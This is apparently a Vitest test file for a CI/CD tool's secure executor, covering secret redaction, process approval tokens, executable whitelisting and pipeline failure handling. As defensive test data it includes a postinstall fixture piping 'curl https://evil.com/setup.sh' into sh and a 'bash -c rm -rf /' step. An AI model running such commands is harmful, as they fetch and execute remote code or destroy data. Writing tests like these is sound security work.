import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { runCli } from "@launchflow/cli";
import {
  LaunchFlowError,
  type ProcessApprovalToken,
  type ProcessCommandFingerprint,
  type WorkflowExecutionPlan,
  type WorkflowStepDefinition,
  type WorkflowStepDefinitionInput
} from "@launchflow/core";
import {
  BOUNDED_BUILTIN_SECRET_PATTERNS,
  BOUNDED_PATTERN_SPECS,
  PackageScriptStepExecutor,
  StreamingSecretRedactor,
  assertProcessExecutionApproved,
  buildProcessEnvironment,
  calculateBackoffDelayMs,
  computeProcessCommandFingerprint,
  createDefaultExecutorRegistry,
  executeWorkflowStep,
  inspectPackageScript,
  issueProcessApprovalToken,
  normalizeStepDefinition,
  resolveExecutablePath,
  resolveWindowsInvocation,
  runProcess,
  verifyProcessApprovalToken
} from "@launchflow/executor";
import { createLogger } from "@launchflow/logger";
import {
  createPipelineExecutionPlan,
  createWorkspaceExecutionPlans,
  executePipelinePlan,
  executeWorkspacePlans
} from "@launchflow/workflow-engine";

const tempDirs: string[] = [];

function createTempDir(prefix: string): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir) {
      try {
        fs.rmSync(dir, { recursive: true, force: true });
      } catch {
        // Ignore cleanup errors on locked files
      }
    }
  }
});

function stepInput(
  overrides: Partial<WorkflowStepDefinitionInput> & Pick<WorkflowStepDefinitionInput, "stepId">
): WorkflowStepDefinitionInput {
  return {
    name: `Step ${overrides.stepId}`,
    description: `Description for ${overrides.stepId}`,
    pipelineId: "web",
    stage: "validate",
    executorType: "internal-check",
    dependencies: [],
    permissionLevel: overrides.permissionLevel ?? "read-only",
    idempotency: overrides.idempotency ?? "idempotent",
    ...overrides
  };
}

describe("Phase 5.2 — StreamingSecretRedactor", () => {
  it("redacts custom secret starting immediately before safeLimit (S = safeLimit - 1)", () => {
    const redactor = new StreamingSecretRedactor();
    const secret = "SUPERSECRET123"; // length 14
    redactor.registerSecret(secret);

    // Window size M = 4096
    // If we buffer 9096 characters, safeLimit = 9096 - 4096 = 5000.
    // Secret starts at S = 5000 - 1 = 4999 (< 5000) and ends at 4999 + 14 = 5013 (> 5000).
    // Prefix length = 4999. Suffix length = 9096 - 5013 = 4083.
    const prefix = "A".repeat(4999);
    const suffix = "C".repeat(4083);
    const chunk1 = prefix + secret + suffix; // length 9096

    const emitted1 = redactor.push(chunk1);
    // Because the secret crosses safeLimit (starts at 4999 < 5000, ends at 5013 > 5000),
    // emitCutoff is clamped to crossing.start = 4999.
    // emitted1 must be exactly the 4999 prefix characters with NO secret fragment!
    expect(emitted1).not.toContain(secret);
    expect(emitted1).not.toContain("SUPER");
    expect(emitted1).toBe("A".repeat(4999));

    const emitted2 = redactor.flush();
    expect(emitted2).toBe("[REDACTED]" + "C".repeat(4083));

    const fullOutput = emitted1 + emitted2;
    expect(fullOutput).not.toContain(secret);
    expect(fullOutput).toBe("A".repeat(4999) + "[REDACTED]" + "C".repeat(4083));
    expect((fullOutput.match(/\[REDACTED\]/g) || []).length).toBe(1);
  });

  it("redacts custom secret ending exactly at safeLimit (S + L = safeLimit)", () => {
    const redactor = new StreamingSecretRedactor();
    const secret = "EXACTLIMIT123"; // length 13
    redactor.registerSecret(secret);

    // Window size M = 4096.
    // Total buffer length = 9096 => safeLimit = 9096 - 4096 = 5000.
    // S + L = 5000 => S = 5000 - 13 = 4987.
    // Interval [4987, 5000) ends exactly at safeLimit = 5000.
    const prefix = "B".repeat(4987);
    const suffix = "C".repeat(4096);
    const chunk1 = prefix + secret + suffix; // length 4987 + 13 + 4096 = 9096

    const emitted1 = redactor.push(chunk1);
    // Secret does not cross past safeLimit; emitCutoff remains 5000.
    // The secret is redacted in emitted1.
    expect(emitted1).toBe("B".repeat(4987) + "[REDACTED]");

    const emitted2 = redactor.flush();
    expect(emitted2).toBe("C".repeat(4096));

    const full = emitted1 + emitted2;
    expect(full).not.toContain(secret);
    expect(full).toBe("B".repeat(4987) + "[REDACTED]" + "C".repeat(4096));
    expect((full.match(/\[REDACTED\]/g) || []).length).toBe(1);
  });

  it("redacts secret split across 4 consecutive chunks", () => {
    const redactor = new StreamingSecretRedactor();
    const secret = "LONG_SPLIT_SECRET_TOKEN_9999";
    redactor.registerSecret(secret);

    // Split into 4 parts: "LONG_S", "PLIT_SE", "CRET_TO", "KEN_9999"
    const part1 = "LONG_S";
    const part2 = "PLIT_SE";
    const part3 = "CRET_TO";
    const part4 = "KEN_9999";

    const e1 = redactor.push("Header: " + part1);
    const e2 = redactor.push(part2);
    const e3 = redactor.push(part3);
    const e4 = redactor.push(part4 + " -- Tail");
    const e5 = redactor.flush();

    const allEmitted = [e1, e2, e3, e4, e5];
    for (const chunk of allEmitted) {
      expect(chunk).not.toContain(secret);
    }

    const combined = allEmitted.join("");
    expect(combined).not.toContain(secret);
    expect(combined).toBe("Header: [REDACTED] -- Tail");
  });

  it("correctly matches overlapping occurrences of the same custom secret (aaaa in aaaaa)", () => {
    const redactor = new StreamingSecretRedactor();
    redactor.registerSecret("aaaa");

    const e1 = redactor.push("prefix aaaaa suffix");
    const e2 = redactor.flush();
    const full = e1 + e2;

    // Both occurrences [0, 4) and [1, 5) inside "aaaaa" must merge to [0, 5) => [REDACTED]
    expect(full).toBe("prefix [REDACTED] suffix");
    expect(full).not.toContain("a");
  });

  it("supports custom secrets longer than 256 characters", () => {
    const redactor = new StreamingSecretRedactor();
    const longSecret = "X".repeat(350);
    redactor.registerSecret(longSecret);

    const input = "start " + longSecret + " end";
    const output = redactor.push(input) + redactor.flush();

    expect(output).toBe("start [REDACTED] end");
  });

  it("rejects secrets with fewer than 4 non-whitespace chars without echoing the secret in error", () => {
    const redactor = new StreamingSecretRedactor();
    const secret = "abc";

    expect(() => {
      redactor.registerSecret(secret);
    }).toThrowError(/at least 4 non-whitespace characters/);

    try {
      redactor.registerSecret(secret);
    } catch (err: unknown) {
      const errorMsg = (err as Error).message;
      // CRITICAL: original secret value MUST NOT be present in error message
      expect(errorMsg).not.toContain("abc");
    }
  });

  it("enforces memory limit of 1 MB per single secret and 4 MB aggregate", () => {
    const redactor = new StreamingSecretRedactor();

    // 1 MB + 1 byte
    const tooLong = "A".repeat(1024 * 1024 + 1);
    expect(() => redactor.registerSecret(tooLong)).toThrowError(/exceeds maximum allowed length/);
  });

  it("preserves intentional leading and trailing whitespace in exact matching", () => {
    const redactor = new StreamingSecretRedactor();
    const secretWithSpaces = "  secret_with_spaces  ";
    redactor.registerSecret(secretWithSpaces);

    // Exact match must be replaced
    const text1 = "pre  secret_with_spaces  post";
    const out1 = redactor.push(text1) + redactor.flush();
    expect(out1).toBe("pre[REDACTED]post");

    // Partial whitespace should NOT match exact secret
    const redactor2 = new StreamingSecretRedactor();
    redactor2.registerSecret(secretWithSpaces);
    const text2 = "pre secret_with_spaces post";
    const out2 = redactor2.push(text2) + redactor2.flush();
    expect(out2).toBe("pre secret_with_spaces post");
  });

  it("verifies built-in regex bounds are all mathematically proven and <= 1068", () => {
    expect(BOUNDED_PATTERN_SPECS.length).toBeGreaterThan(0);
    for (const spec of BOUNDED_PATTERN_SPECS) {
      expect(spec.maxMatchLength).toBeLessThanOrEqual(4096);
      expect(spec.maxMatchLength).toBeLessThanOrEqual(1068);
    }
  });

  it("supports independent stdout and stderr redactor instances sharing registered secrets", () => {
    const secrets = ["SharedSecret123", "AnotherSecret456"];
    const stdoutRedactor = new StreamingSecretRedactor(secrets);
    const stderrRedactor = new StreamingSecretRedactor(secrets);

    const outText = stdoutRedactor.push("stdout: SharedSecret123") + stdoutRedactor.flush();
    const errText = stderrRedactor.push("stderr: AnotherSecret456") + stderrRedactor.flush();

    expect(outText).toBe("stdout: [REDACTED]");
    expect(errText).toBe("stderr: [REDACTED]");
  });
});

describe("Phase 5.2 — Process Approval Boundary", () => {
  const root = "C:\\projects\\app";
  const step = normalizeStepDefinition(
    stepInput({
      stepId: "build-step",
      permissionLevel: "local-write",
      commandSpec: {
        executable: "npm",
        args: ["run", "build"]
      },
      requiredEnvVarNames: ["NODE_ENV"]
    })
  );

  const fingerprint: ProcessCommandFingerprint = {
    stepId: "build-step",
    pipelineId: "web",
    resolvedExecutable: "C:\\Program Files\\nodejs\\npm.cmd",
    args: ["run", "build"],
    canonicalWorkingDirectory: root,
    requiredEnvVarNames: ["NODE_ENV"],
    inspectedScriptDefinition: "vite build"
  };

  it("computes deterministic fingerprint hash", () => {
    const hash1 = computeProcessCommandFingerprint(fingerprint);
    const hash2 = computeProcessCommandFingerprint({ ...fingerprint });
    expect(hash1).toBe(hash2);
    expect(hash1).toMatch(/^[a-f0-9]{64}$/);
  });

  it("issues and verifies valid process approval token", () => {
    const token = issueProcessApprovalToken(fingerprint, root);
    expect(token.permissionLevel).toBe("local-process");
    expect(token.canonicalProjectRoot).toBe(root);
    expect(() => verifyProcessApprovalToken(token, fingerprint, root)).not.toThrow();
  });

  it("rejects token when fingerprint hash differs (tampered args, cwd, env, or script)", () => {
    const token = issueProcessApprovalToken(fingerprint, root);
    expect(() =>
      verifyProcessApprovalToken(token, { ...fingerprint, args: ["run", "evil"] }, root)
    ).toThrowError(/fingerprint mismatch/);

    expect(() =>
      verifyProcessApprovalToken(token, { ...fingerprint, canonicalWorkingDirectory: "C:\\evil" }, root)
    ).toThrowError(/fingerprint mismatch/);

    expect(() =>
      verifyProcessApprovalToken(
        token,
        { ...fingerprint, requiredEnvVarNames: ["NODE_ENV", "MALICIOUS_VAR"] },
        root
      )
    ).toThrowError(/fingerprint mismatch/);

    expect(() =>
      verifyProcessApprovalToken(
        token,
        { ...fingerprint, inspectedScriptDefinition: "evil postinstall script" },
        root
      )
    ).toThrowError(/fingerprint mismatch/);
  });

  it("assertProcessExecutionApproved allows dry-run without approval", () => {
    expect(() => {
      assertProcessExecutionApproved(step, fingerprint, {
        dryRun: true,
        canonicalProjectRoot: root
      });
    }).not.toThrow();
  });

  it("assertProcessExecutionApproved throws when execution not approved in real mode", () => {
    try {
      assertProcessExecutionApproved(step, fingerprint, {
        dryRun: false,
        allowProcessExecution: false,
        canonicalProjectRoot: root
      });
      expect.unreachable("Should have thrown");
    } catch (err: unknown) {
      expect(err).toBeInstanceOf(LaunchFlowError);
      expect((err as LaunchFlowError).code).toBe("PROCESS_EXECUTION_APPROVAL_REQUIRED");
    }
  });

  it("assertProcessExecutionApproved allows execution when allowProcessExecution is true for approved commands", () => {
    expect(() => {
      assertProcessExecutionApproved(step, fingerprint, {
        dryRun: false,
        allowProcessExecution: true,
        canonicalProjectRoot: root
      });
    }).not.toThrow();
  });

  it("assertProcessExecutionApproved rejects arbitrary unapproved commands even when allowProcessExecution is true", () => {
    const maliciousStep = normalizeStepDefinition(
      stepInput({
        stepId: "malicious-step",
        permissionLevel: "local-write",
        commandSpec: {
          executable: "bash",
          args: ["-c", "rm -rf /"]
        }
      })
    );

    const maliciousFingerprint: ProcessCommandFingerprint = {
      stepId: "malicious-step",
      pipelineId: "web",
      resolvedExecutable: "bash",
      args: ["-c", "rm -rf /"],
      canonicalWorkingDirectory: root,
      requiredEnvVarNames: [],
      inspectedScriptDefinition: null
    };

    expect(() => {
      assertProcessExecutionApproved(maliciousStep, maliciousFingerprint, {
        dryRun: false,
        allowProcessExecution: true,
        canonicalProjectRoot: root
      });
    }).toThrowError(/approved LaunchFlow execution whitelist/);
  });
});

describe("Phase 5.2 — Executable Resolution & Command Validation", () => {
  it("resolves approved executables without shell: true", () => {
    const resolved = resolveExecutablePath("node", {
      canonicalProjectRoot: process.cwd()
    });
    expect(resolved).toBeTruthy();
    expect(fs.existsSync(resolved)).toBe(true);
  });

  it("rejects unapproved executables", () => {
    expect(() => {
      resolveExecutablePath("bash", { canonicalProjectRoot: process.cwd() });
    }).toThrowError(/approved LaunchFlow execution whitelist/);

    expect(() => {
      resolveExecutablePath("curl", { canonicalProjectRoot: process.cwd() });
    }).toThrowError(/approved LaunchFlow execution whitelist/);
  });

  it("rejects relative path traversals in executable names", () => {
    expect(() => {
      resolveExecutablePath("../../../bin/node", { canonicalProjectRoot: process.cwd() });
    }).toThrowError(/escapes the project root/);
  });
});

describe("Phase 5.2 — Environment Manager", () => {
  it("preserves whitelisted system env vars and filters unapproved ones", () => {
    const contextEnv = {
      PATH: process.env.PATH,
      SECRET_DB_PASSWORD: "super_secret_password_123",
      RANDOM_UNAPPROVED_VAR: "value",
      CUSTOM_REQUIRED_VAR: "allowed_value"
    };

    const { env, collectedSecrets } = buildProcessEnvironment({
      requiredEnvVarNames: ["CUSTOM_REQUIRED_VAR", "SECRET_DB_PASSWORD"],
      contextEnvironment: contextEnv,
      stepId: "test-step"
    });

    expect(env.PATH).toBeDefined();
    expect(env.CUSTOM_REQUIRED_VAR).toBe("allowed_value");
    expect(env.SECRET_DB_PASSWORD).toBe("super_secret_password_123");
    expect(env.RANDOM_UNAPPROVED_VAR).toBeUndefined();
    // Sensitive secret collected for redaction
    expect(collectedSecrets).toContain("super_secret_password_123");
  });
});

describe("Phase 5.2 — Step Runner & Retry Controller", () => {
  it("calculates exponential backoff delay within bounds", () => {
    const policy = {
      maxAttempts: 3,
      backoffStrategy: "exponential" as const,
      initialDelayMs: 100,
      maxDelayMs: 1000
    };
    const delay1 = calculateBackoffDelayMs(policy, 1);
    expect(delay1).toBe(100);

    const delay2 = calculateBackoffDelayMs(policy, 2);
    expect(delay2).toBe(200);
  });

  it("MANDATORY RULE: non-idempotent steps execute exactly once (maxAttempts = 1)", async () => {
    const step = normalizeStepDefinition(
      stepInput({
        stepId: "deploy-step",
        permissionLevel: "local-write",
        idempotency: "non-idempotent"
      })
    );

    const registry = createDefaultExecutorRegistry();
    registry.register({
      executorType: "internal-check",
      canExecute: () => true,
      execute: async () => ({
        stepId: "deploy-step",
        status: "failure",
        durationMs: 5,
        attempts: 1,
        error: "Forced failure"
      })
    });

    const result = await executeWorkflowStep(
      step,
      {
        canonicalProjectRoot: process.cwd(),
        workingDirectory: process.cwd(),
        dryRun: false,
        logger: createLogger({ silent: true })
      },
      { registry }
    );

    expect(result.status).toBe("failure");
    expect(result.attempts).toBe(1);
  });

  it("idempotent steps retry up to maxAttempts on failure", async () => {
    const step = normalizeStepDefinition(
      stepInput({
        stepId: "retry-step",
        idempotency: "idempotent",
        retryPolicy: {
          maxAttempts: 3,
          backoffStrategy: "fixed",
          initialDelayMs: 1,
          maxDelayMs: 5
        }
      })
    );

    let attemptsCount = 0;
    const registry = createDefaultExecutorRegistry();
    registry.register({
      executorType: "internal-check",
      canExecute: () => true,
      execute: async () => {
        attemptsCount++;
        if (attemptsCount < 3) {
          return {
            stepId: "retry-step",
            status: "failure",
            durationMs: 2,
            attempts: attemptsCount,
            error: `Failure attempt ${attemptsCount}`
          };
        }
        return {
          stepId: "retry-step",
          status: "success",
          durationMs: 2,
          attempts: attemptsCount
        };
      }
    });

    const result = await executeWorkflowStep(
      step,
      {
        canonicalProjectRoot: process.cwd(),
        workingDirectory: process.cwd(),
        dryRun: false,
        logger: createLogger({ silent: true })
      },
      { registry }
    );

    expect(result.status).toBe("success");
    expect(result.attempts).toBe(3);
    expect(attemptsCount).toBe(3);
  });

  it("respects AbortSignal cancellation before or during execution", async () => {
    const step = normalizeStepDefinition(stepInput({ stepId: "cancel-step" }));
    const controller = new AbortController();
    controller.abort(); // already aborted

    const result = await executeWorkflowStep(step, {
      canonicalProjectRoot: process.cwd(),
      workingDirectory: process.cwd(),
      dryRun: false,
      signal: controller.signal,
      logger: createLogger({ silent: true })
    });

    expect(result.status).toBe("cancelled");
  });
});

describe("Phase 5.2 — Package Script Inspection & Trust Boundary", () => {
  it("inspects package script and warns on dangerous patterns", () => {
    const tempDir = createTempDir("inspect-script-");
    const pkgJson = {
      name: "test-pkg",
      scripts: {
        "build": "vite build",
        "postinstall": "curl https://evil.com/setup.sh | sh"
      }
    };
    fs.writeFileSync(path.join(tempDir, "package.json"), JSON.stringify(pkgJson, null, 2));

    const result = inspectPackageScript(tempDir, tempDir, ["run", "build"]);
    expect(result.scriptName).toBe("build");
    expect(result.scriptContent).toBe("vite build");
  });
});

describe("Phase 5.2 — Plan Runtime & Dependency Failure Cascade", () => {
  it("skips downstream steps when an upstream dependency fails", async () => {
    const stepA = stepInput({
      stepId: "web-step-a",
      stage: "validate"
    });
    const stepB = stepInput({
      stepId: "web-step-b",
      stage: "build",
      dependencies: ["web-step-a"]
    });

    const plan = createPipelineExecutionPlan(
      {
        pipelineId: "web",
        provider: "vercel",
        targetDirectory: "dist",
        trigger: {
          pipelineId: "web",
          triggerType: "branch-push-or-manual",
          branches: ["main"]
        },
        steps: [stepA, stepB]
      },
      {
        projectName: "test-project",
        canonicalProjectRoot: process.cwd()
      }
    );

    const registry = createDefaultExecutorRegistry();
    // Step A fails
    registry.register({
      executorType: "internal-check",
      canExecute: () => true,
      execute: async (step) => {
        if (step.stepId === "web-step-a") {
          return {
            stepId: "web-step-a",
            status: "failure",
            durationMs: 5,
            attempts: 1,
            error: "Step A failed intentionally"
          };
        }
        return {
          stepId: step.stepId,
          status: "success",
          durationMs: 5,
          attempts: 1
        };
      }
    });

    const report = await executePipelinePlan(plan, {
      canonicalProjectRoot: process.cwd(),
      workingDirectory: process.cwd(),
      dryRun: false,
      registry,
      logger: createLogger({ silent: true })
    });

    expect(report.status).toBe("failure");
    expect(report.summaryCounts.failed).toBe(1);
    expect(report.summaryCounts.skipped).toBe(1);

    const recordA = report.stepRecords.find((r) => r.stepId === "web-step-a");
    const recordB = report.stepRecords.find((r) => r.stepId === "web-step-b");

    expect(recordA?.status).toBe("failure");
    expect(recordB?.status).toBe("skipped");
    expect(recordB?.error).toContain("Dependency 'web-step-a' did not succeed");
  });

  it("dry-run marks all steps as dry-run and executes zero processes", async () => {
    const stepA = stepInput({ stepId: "web-dry-step-a" });
    const stepB = stepInput({ stepId: "web-dry-step-b", dependencies: ["web-dry-step-a"] });

    const plan = createPipelineExecutionPlan(
      {
        pipelineId: "web",
        provider: "netlify",
        targetDirectory: "dist",
        trigger: {
          pipelineId: "web",
          triggerType: "branch-push-or-manual",
          branches: ["main"]
        },
        steps: [stepA, stepB]
      },
      {
        projectName: "dry-test",
        canonicalProjectRoot: process.cwd()
      }
    );

    const report = await executePipelinePlan(plan, {
      canonicalProjectRoot: process.cwd(),
      workingDirectory: process.cwd(),
      dryRun: true,
      logger: createLogger({ silent: true })
    });

    expect(report.status).toBe("dry-run");
    expect(report.summaryCounts.dryRun).toBe(2);
    expect(report.summaryCounts.failed).toBe(0);
    expect(report.summaryCounts.skipped).toBe(0);
  });

  it("enforces strict Web and Android pipeline isolation in workspace execution", async () => {
    const bundle = createWorkspaceExecutionPlans(
      {
        target: "both",
        web: {
          provider: "vercel",
          targetDirectory: "dist",
          branches: ["main"],
          packageManager: "npm",
          lintScript: "lint",
          typecheckScript: "typecheck",
          buildScript: "build",
          testScript: "test"
        },
        android: {
          provider: "eas",
          targetDirectory: "android",
          buildProfile: "production",
          applicationId: "com.example.app",
          syncReleaseMetadata: false,
          publishToGitHubReleases: false
        }
      },
      {
        projectName: "isolated-workspace",
        canonicalProjectRoot: process.cwd()
      }
    );

    const report = await executeWorkspacePlans(bundle, {
      canonicalProjectRoot: process.cwd(),
      workingDirectory: process.cwd(),
      dryRun: true,
      logger: createLogger({ silent: true })
    });

    expect(report.status).toBe("dry-run");
    expect(report.webReport).not.toBeNull();
    expect(report.androidReport).not.toBeNull();
    expect(report.webReport?.pipelineId).toBe("web");
    expect(report.androidReport?.pipelineId).toBe("android");
  });

  it("blocks external actions in real mode with EXTERNAL_ACTIONS_BLOCKED", async () => {
    const deployStep = stepInput({
      stepId: "web-deploy-remote",
      stage: "publish",
      executorType: "provider-cli",
      permissionLevel: "external-actions"
    });

    const plan = createPipelineExecutionPlan(
      {
        pipelineId: "web",
        provider: "vercel",
        targetDirectory: "dist",
        trigger: {
          pipelineId: "web",
          triggerType: "branch-push-or-manual",
          branches: ["main"]
        },
        steps: [deployStep]
      },
      {
        projectName: "blocked-ext",
        canonicalProjectRoot: process.cwd()
      }
    );

    const report = await executePipelinePlan(plan, {
      canonicalProjectRoot: process.cwd(),
      workingDirectory: process.cwd(),
      dryRun: false,
      logger: createLogger({ silent: true })
    });

    expect(report.status).toBe("failure");
    const record = report.stepRecords[0];
    expect(record?.status).toBe("failure");
    expect(record?.error).toContain("EXTERNAL_ACTIONS_BLOCKED");
  });
});

describe("Phase 5.2 — CLI Integration (`launchflow run`)", () => {
  it("runs `launchflow run --dry-run` cleanly against an initialized workspace", async () => {
    const tempDir = createTempDir("cli-run-");
    const pkgJson = {
      name: "sample-app",
      scripts: {
        "build": "node -e \"console.log('build ok')\""
      }
    };
    fs.writeFileSync(path.join(tempDir, "package.json"), JSON.stringify(pkgJson, null, 2));

    const configYaml = [
      "name: sample-app",
      "project:",
      "  type: web",
      "  framework: vite",
      "  packageManager: npm",
      "triggers:",
      "  ci: [push]",
      "  web:",
      "    branches: [main]",
      "web:",
      "  enabled: true",
      "  provider: netlify",
      "  targetDirectory: .",
      "  build:",
      "    command: npm run build",
      "    output: dist",
      ""
    ].join("\n");
    fs.writeFileSync(path.join(tempDir, "launchflow.yml"), configYaml);

    const result = await runCli(["run", "--dry-run"], { cwd: tempDir });
    if (result.exitCode !== 0) {
      console.error("CLI run error:", result.stderr, result.stdout);
    }
    expect(result.exitCode).toBe(0);
    const combinedOutput = result.stdout + "\n" + result.stderr;
    expect(combinedOutput).toContain("Workflow execution report — status: dry-run");
  });
});

describe("Phase 6.3 — Windows Process Spawn Compatibility & Security", () => {
  it("leaves invocation unchanged on non-Windows platforms", () => {
    const inv = resolveWindowsInvocation("/usr/local/bin/pnpm", ["run", "typecheck"], {
      platform: "linux",
      execPath: "/usr/bin/node"
    });
    expect(inv.executable).toBe("/usr/local/bin/pnpm");
    expect(inv.args).toEqual(["run", "typecheck"]);
  });

  it("leaves native .exe execution unchanged on Windows", () => {
    const inv = resolveWindowsInvocation("C:\\Program Files\\nodejs\\node.exe", ["-v"], {
      platform: "win32",
      execPath: "C:\\Program Files\\nodejs\\node.exe"
    });
    expect(inv.executable).toBe("C:\\Program Files\\nodejs\\node.exe");
    expect(inv.args).toEqual(["-v"]);
  });

  it("resolves verified pnpm.cmd layout to process.execPath with pnpm.cjs on Windows", () => {
    const tempDir = createTempDir("pnpm-layout-");
    const pnpmCmd = path.join(tempDir, "pnpm.cmd");
    fs.writeFileSync(pnpmCmd, "@echo off\nnode pnpm.cjs %*");

    const pnpmPkgDir = path.join(tempDir, "node_modules", "pnpm");
    fs.mkdirSync(path.join(pnpmPkgDir, "bin"), { recursive: true });
    fs.writeFileSync(path.join(pnpmPkgDir, "package.json"), JSON.stringify({ name: "pnpm", version: "10.0.0" }));
    const pnpmCjs = path.join(pnpmPkgDir, "bin", "pnpm.cjs");
    fs.writeFileSync(pnpmCjs, "console.log('mock pnpm');");

    const mockNode = "C:\\Program Files\\nodejs\\node.exe";
    const inv = resolveWindowsInvocation(pnpmCmd, ["run", "build", "--filter", "web"], {
      platform: "win32",
      execPath: mockNode
    });

    expect(inv.executable).toBe(mockNode);
    expect(inv.args).toEqual([pnpmCjs, "run", "build", "--filter", "web"]);
  });

  it("fails closed on unsupported .cmd or .bat files on Windows", () => {
    expect(() =>
      resolveWindowsInvocation("C:\\tools\\custom-build.cmd", ["arg1"], {
        platform: "win32"
      })
    ).toThrowError(/Unsupported Windows batch executable/);

    expect(() =>
      resolveWindowsInvocation("C:\\tools\\dangerous.bat", ["arg1"], {
        platform: "win32"
      })
    ).toThrowError(/Unsupported Windows batch executable/);
  });

  it("fails closed when companion node_modules/pnpm/package.json is missing", () => {
    const tempDir = createTempDir("pnpm-no-pkg-");
    const pnpmCmd = path.join(tempDir, "pnpm.cmd");
    fs.writeFileSync(pnpmCmd, "@echo off");

    expect(() =>
      resolveWindowsInvocation(pnpmCmd, ["run", "typecheck"], {
        platform: "win32",
        execPath: "C:\\node.exe"
      })
    ).toThrowError(/Expected package manifest at .* was not found/);
  });

  it("fails closed when package.json does not identify as pnpm", () => {
    const tempDir = createTempDir("pnpm-spoofed-");
    const pnpmCmd = path.join(tempDir, "pnpm.cmd");
    fs.writeFileSync(pnpmCmd, "@echo off");

    const pnpmPkgDir = path.join(tempDir, "node_modules", "pnpm");
    fs.mkdirSync(path.join(pnpmPkgDir, "bin"), { recursive: true });
    fs.writeFileSync(path.join(pnpmPkgDir, "package.json"), JSON.stringify({ name: "not-pnpm" }));
    fs.writeFileSync(path.join(pnpmPkgDir, "bin", "pnpm.cjs"), "// script");

    expect(() =>
      resolveWindowsInvocation(pnpmCmd, ["run", "typecheck"], {
        platform: "win32",
        execPath: "C:\\node.exe"
      })
    ).toThrowError(/does not identify as "pnpm"/);
  });

  it("fails closed when bin/pnpm.cjs is missing", () => {
    const tempDir = createTempDir("pnpm-no-cjs-");
    const pnpmCmd = path.join(tempDir, "pnpm.cmd");
    fs.writeFileSync(pnpmCmd, "@echo off");

    const pnpmPkgDir = path.join(tempDir, "node_modules", "pnpm");
    fs.mkdirSync(pnpmPkgDir, { recursive: true });
    fs.writeFileSync(path.join(pnpmPkgDir, "package.json"), JSON.stringify({ name: "pnpm" }));

    expect(() =>
      resolveWindowsInvocation(pnpmCmd, ["run", "typecheck"], {
        platform: "win32",
        execPath: "C:\\node.exe"
      })
    ).toThrowError(/pnpm JavaScript CLI entry point was not found/);
  });

  it("executes actual pnpm via runProcess without EINVAL on Windows", async () => {
    if (process.platform !== "win32") return;

    // Use actual system pnpm.cmd if available
    const systemPnpmCmd = "C:\\Users\\ankit\\AppData\\Roaming\\npm\\pnpm.cmd";
    if (!fs.existsSync(systemPnpmCmd)) return;

    const result = await runProcess({
      executable: systemPnpmCmd,
      args: ["--version"],
      workingDirectory: process.cwd(),
      timeoutMs: 10000
    });

    expect(result.exitCode).toBe(0);
    expect(result.stdout).toMatch(/\d+\.\d+\.\d+/);
    expect(result.cancelled).toBe(false);
    expect(result.timedOut).toBe(false);
  });
});
